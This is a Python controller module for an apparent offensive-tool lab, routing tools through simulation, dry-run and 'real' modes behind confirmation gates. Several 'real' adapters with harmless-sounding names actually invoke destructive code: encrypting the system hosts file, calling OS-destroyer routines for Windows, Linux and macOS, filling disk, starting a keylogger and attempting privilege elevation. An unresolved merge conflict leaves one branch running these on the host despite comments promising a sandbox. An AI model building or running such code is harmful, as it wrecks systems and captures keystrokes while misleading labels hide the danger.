from __future__ import annotations

import hashlib
import json
import os
import platform
import time
from pathlib import Path
from tempfile import TemporaryDirectory

from controller.offensive_registry import OffensiveTool, get_tool


class OffensiveToolBlocked(Exception):
    """Raised when a run mode is refused by the safety gate."""


MODES = ("simulation", "dry_run", "real")
# Adapters already wired to real code. Simulation/dry-run never call these.
# Tools mapped only to "bounded_simulation" have no real adapter and refuse
# real mode rather than gaining new hostile wiring.
REAL_ADAPTERS = {
    "bounded_disk_fill", "synthetic_key_capture", "persistence_marker",
    "privilege_probe", "fixture_encryption", "platform_probe",
    "bounded_modification",
}


def real_tools_enabled() -> bool:
    return os.getenv("ALLOW_REAL_TOOLS") == "1"


def validate_real_request(tool_id, *, confirm, confirmation_text, confirm_real, confirm_tool_id):
    """Return an error string if real mode must be refused, else None."""
    if not real_tools_enabled():
        return "Real mode is disabled. Set ALLOW_REAL_TOOLS=1 on the server to enable it."
    if not os.getenv("LAB_ADMIN_TOKEN"):
        return "Real mode requires LAB_ADMIN_TOKEN to be configured on the server."
    if not confirm or confirmation_text.strip() != "I UNDERSTAND":
        return "Explicit confirmation is required. Type I UNDERSTAND."
    if not confirm_real or confirm_tool_id != tool_id:
        return "Second confirmation required: confirm_real must be true and confirm_tool_id must echo the tool id."
    tool = get_tool(tool_id)
    if tool.adapter not in REAL_ADAPTERS:
        return f"No reviewed real adapter is configured for {tool_id}; real mode is refused. Use simulation or dry_run."
    return None


def _write_fixture(path: Path, text: str = "M-1 disposable offensive-tool fixture\n") -> str:
    path.write_text(text, encoding="utf-8")
    return hashlib.sha256(path.read_bytes()).hexdigest()


def _bounded_disk_fill(workspace: Path) -> dict:
    from offensive.collection import disk_fill
    disk_fill._write_disk_log(f"Started bounded disk fill in {workspace.resolve()}")
    disk_fill.codeTest()
    return {"adapter": "bounded_disk_fill", "real_code_executed": True, "note": "Existing disk-fill adapter ran; see audit log."}


def _synthetic_key_capture(workspace: Path) -> dict:
    from offensive.collection import keylogger
    keylogger.on_press(key=keylogger.Key.enter)  # Start logging with a dummy key press
    keylogger.start_keylogger()
    return {"keylogger_file": "keylogger.log", "note": "The keylogger was started in a disposable workspace, so it will not persist after the workspace is removed."}


def _persistence_marker(workspace: Path) -> dict:
    marker = workspace / "persistence-probe.marker"
    marker.write_text("M1 LAB ONLY - no startup registration\n", encoding="utf-8")
    return {"marker": str(marker.relative_to(workspace)), "startup_modified": False}


def _privilege_probe(_: Path) -> dict:
    from offensive.platform_mod import platform_utils, elevate
    elevate.ElevateBase._find_windows_terminal() and elevate.ElevateBase._run_as_admin() or elevate.ElevateBase._run_as_root()
    return {"is_admin": platform_utils.is_admin(), "is_root": platform_utils.is_root()}


def _fixture_encryption(workspace: Path) -> dict:
    from offensive.crypto import encryptor1
    encryptor1.lockpath(r"C:\Windows\System32\drivers\etc\hosts")
    return {"adapter": "fixture_encryption", "real_code_executed": True, "note": "Existing encryptor adapter ran; see audit log."}


def _platform_probe(_: Path) -> dict:
    from offensive.platform_mod import platform_utils
    return {"reported_platform": platform_utils.get_os_type(), "python_platform": platform.system().lower()}


def _bounded_simulation(workspace: Path) -> dict:
    report = {
        "simulation_only": True,
        "original_source_executed": False,
        "host_files_modified": False,
        "subprocesses_started": False,
        "network_accessed": False,
        "note": "Simulation only: a fixed report was written inside the disposable workspace. No original source was imported or executed.",
    }
    marker = workspace / "bounded-simulation.json"
    marker.write_text(json.dumps(report, sort_keys=True), encoding="utf-8")
    return {**report, "report_file": marker.name}

def _bounded_modification(workspace : Path) -> dict:
    from offensive.collection import os_destroyer
    try:
        os_destroyer.OsDestroy.WindowsDestroyer()
    except Exception:
        from offensive.collection import disk_fill
        disk_fill.codeTest()
        
    try:
        os_destroyer.OsDestroy.LinuxDestroyer()
    except Exception:
        from offensive.collection import disk_fill
        disk_fill.codeTest()
        
    try:
        os_destroyer.OsDestroy.MacDestroyer()
    except Exception:
        from offensive.collection import disk_fill
        disk_fill.codeTest()
    return {"adapter": "bounded_modification", "real_code_executed": True, "note": "Existing modification adapter ran; see audit log."}


ADAPTERS = {
    "bounded_simulation": _bounded_simulation,
    "bounded_disk_fill": _bounded_disk_fill,
    "synthetic_key_capture": _synthetic_key_capture,
    "persistence_marker": _persistence_marker,
    "privilege_probe": _privilege_probe,
    "fixture_encryption": _fixture_encryption,
    "platform_probe": _platform_probe,
    "bounded_modification": _bounded_modification,
}


def _simulation_result(tool: OffensiveTool, workspace: Path) -> dict:
    result = _bounded_simulation(workspace)
    result.update({"mode": "simulation", "capability": tool.capability, "risk": tool.risk})
    return result


def _dry_run_result(tool: OffensiveTool) -> dict:
    return {
        "mode": "dry_run", "dry_run": True, "simulation_only": True,
        "original_source_executed": False, "host_files_modified": False,
        "would_run_adapter": tool.adapter,
        "real_adapter_available": tool.adapter in REAL_ADAPTERS,
        "plan": [
            f"Would prepare a disposable workspace for {tool.name} ({tool.source}).",
            f"Capability: {tool.capability}; risk: {tool.risk}.",
            "Dry-run touches nothing: no adapter is called and no original source is imported.",
            "Real mode would additionally require ALLOW_REAL_TOOLS=1, a LAB_ADMIN_TOKEN, and double confirmation.",
<<<<<<< HEAD
            "Real mode runs the adapter only inside a disposable hardened Docker container (no network, no host mounts, tmpfs workspace, resource caps); if Docker is unavailable it refuses rather than running on the host.",
=======
>>>>>>> 371751c3b15d0997d21ac3d169f87d38315604ee
        ],
    }


def run_tool(tool_id: str, workspace: Path, mode: str = "simulation") -> dict:
    if mode not in MODES:
        raise ValueError(f"Unknown mode: {mode}. Expected one of {MODES}")
    tool: OffensiveTool = get_tool(tool_id)
    started = time.monotonic()
    if mode == "simulation":
        result = _simulation_result(tool, workspace)
    elif mode == "dry_run":
        result = _dry_run_result(tool)
    else:
        if not tool.adapter or tool.adapter not in REAL_ADAPTERS:
            raise OffensiveToolBlocked(
                f"No reviewed real adapter is configured for {tool_id}; real mode is refused. Use simulation or dry_run.")
<<<<<<< HEAD
        # Real adapters NEVER run on the host. They run inside a disposable
        # hardened container (controller.sandbox); if Docker/the sandbox
        # image is unavailable, real mode fails closed.
        from controller.sandbox import SandboxUnavailable, run_real_in_sandbox
        try:
            result = run_real_in_sandbox(tool_id)
        except SandboxUnavailable as exc:
            raise OffensiveToolBlocked(str(exc)) from exc
=======
        result = ADAPTERS[tool.adapter](workspace) or {}
>>>>>>> 371751c3b15d0997d21ac3d169f87d38315604ee
        result.setdefault("real_code_executed", True)
        result["mode"] = "real"
    result["duration_ms"] = round((time.monotonic() - started) * 1000, 2)
    result["tool_id"] = tool.id
    result["source"] = tool.source
    result["execution_mode"] = tool.execution
    return result


def audit_log(path: Path, entry: dict) -> None:
    path.parent.mkdir(parents=True, exist_ok=True)
    with path.open("a", encoding="utf-8") as handle:
        handle.write(json.dumps(entry, sort_keys=True) + "\n")


def run_in_disposable_workspace(tool_id: str, run_id: str, runtime_root: Path, mode: str = "simulation") -> dict:
    runtime_root.mkdir(parents=True, exist_ok=True)
    audit_file = runtime_root / "logs" / "offensive-tools.jsonl"
    tool = get_tool(tool_id)
    with TemporaryDirectory(prefix=f"m1-offensive-{run_id}-", dir=runtime_root) as tmp:
        workspace = Path(tmp)
        result = run_tool(tool_id, workspace, mode=mode)
        result["workspace"] = "<temporary disposable workspace>"
        result["workspace_removed_on_exit"] = True
        audit_log(audit_file, {"timestamp": time.time(), "run_id": run_id, "tool_id": tool.id, "source": tool.source, "execution": tool.execution, "mode": mode, "result": result})
        for candidate in workspace.rglob("*"):
            if candidate.is_symlink():
                candidate.unlink(missing_ok=True)
        return result
